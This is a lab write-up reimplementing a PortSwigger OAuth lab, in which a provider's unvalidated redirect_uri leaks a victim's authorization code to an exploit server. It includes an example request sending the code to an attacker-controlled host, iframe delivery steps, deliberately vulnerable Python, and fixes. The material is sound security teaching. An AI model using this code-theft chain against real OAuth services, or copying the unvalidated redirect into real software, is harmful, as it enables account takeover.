# Lab: OAuth account hijacking via redirect_uri

> **PortSwigger Web Security Academy — PRACTITIONER** · white-box reimplementation (Python/aiohttp + Docker)
>
> **Objective:** the OAuth service fails to validate `redirect_uri`. Leak the admin's authorization code to your exploit server, feed it to the blog's callback, and take over the admin's account. Delete carlos.
>
> **Account:** social `wiener:peter`

A white-box recreation: one process plays the **blog** (`blog.lvh.me:4300`), the **social network** (`social.lvh.me:4300`) and the **exploit server** (`exploit.lvh.me:4300`, with an access log), routed by Host header.

---

## 1. TL;DR — run it

```bash
docker compose up --build
```

| Site | URL | Role |
|---|---|---|
| Blog | http://blog.lvh.me:4300 | client app + `/oauth-callback` |
| Social network | http://social.lvh.me:4300 | OAuth provider (accepts ANY redirect_uri) |
| Exploit server | http://exploit.lvh.me:4300 | iframe target with access log (`/log`) |

```bash
python tests/verify_redirect_uri.py   # full chain (plain Python, no deps)
```

---

## 2. The challenge

The authorization endpoint echoes whatever `redirect_uri` it is given straight into the `302 Location` — no whitelist, no exact-match. Whoever controls the victim's browser (via an iframe on the exploit server) can point the code redirect at themselves:

```
GET /auth?client_id=...&redirect_uri=http://exploit.lvh.me:4300/leak&response_type=code
→ 302 http://exploit.lvh.me:4300/leak?code=VICTIMS-CODE
```

The victim (with an active social session) never sees a login prompt — the code is issued silently and lands in the attacker's access log. The attacker then presents it to the blog's `/oauth-callback` and is logged in as the victim.

---

## 3. Step-by-step solution (mirrors the official one)

1. Log in with your social account (`wiener:peter`) and study the `GET /auth?...` request — note the redirect happens instantly (you have a social session).
2. Send `/auth` to Repeater; try `redirect_uri=http://exploit...` — **no error**, your input lands in the `Location` header.
3. Deliver an iframe pointing at `/auth?...redirect_uri=http://exploit.../leak...` to the victim.
4. Read the victim's code from the exploit access log.
5. Visit `http://blog.../oauth-callback?code=STOLEN-CODE` → logged in as admin.
6. Open the admin panel → delete carlos.

Raw transcript ([evidence/raw-redirect-uri-transcript.txt](evidence/raw-redirect-uri-transcript.txt)).

---

## 4. White-box: the vulnerable code

**The unvalidated redirect** (`server.py` → `social_auth`):

```python
redirect_uri = request.query.get("redirect_uri", "")   # attacker-controlled
code = secrets.token_hex(16)
CODES[code] = user
return web.HTTPFound(f"{redirect_uri}?code={code}")      # ⚠ echoed verbatim
```

**The trusting callback** (`server.py` → `oauth_callback`): exchanges any valid code for a session of the user the code was issued for — the attacker doesn't need the victim's credentials, just the code the victim's browser was tricked into handing over.

Data flow:

```
victim's browser → iframe → GET /auth?redirect_uri=ATTACKER
   → 302 ATTACKER?code=VICTIM-CODE        (code leaks to the attacker's log)
attacker → GET /oauth-callback?code=VICTIM-CODE
   → session created for the VICTIM's account → admin panel → carlos deleted
```

---

## 5. The fixes

| Layer | Flaw | Fix |
|---|---|---|
| Authorization endpoint | `redirect_uri` not validated | exact-match against the registered whitelist (no partial/wildcard) |
| Callback | trusts any valid code | bind the code to the redirect_uri/client; single-use; short TTL |
| Session | silent issuance for active sessions | require re-authentication/interaction for code issuance |
| Transport | codes in URL query strings | use the authorization-code + PKCE flow with a backend channel |

---

## 6. Learning checklist

- [ ] Confirm `redirect_uri` accepts arbitrary values.
- [ ] Leak your own code to the exploit server first (self-test).
- [ ] Deliver the iframe to the victim and read their code from the log.
- [ ] Complete the flow with the stolen code and delete carlos.

---

*White-box reimplementation for the [PortSwigger Labs write-ups collection](../../../README.md). Source: PortSwigger Web Security Academy — [OAuth account hijacking via redirect_uri](https://portswigger.net/web-security/oauth/lab-oauth-account-hijacking-via-redirect-uri).*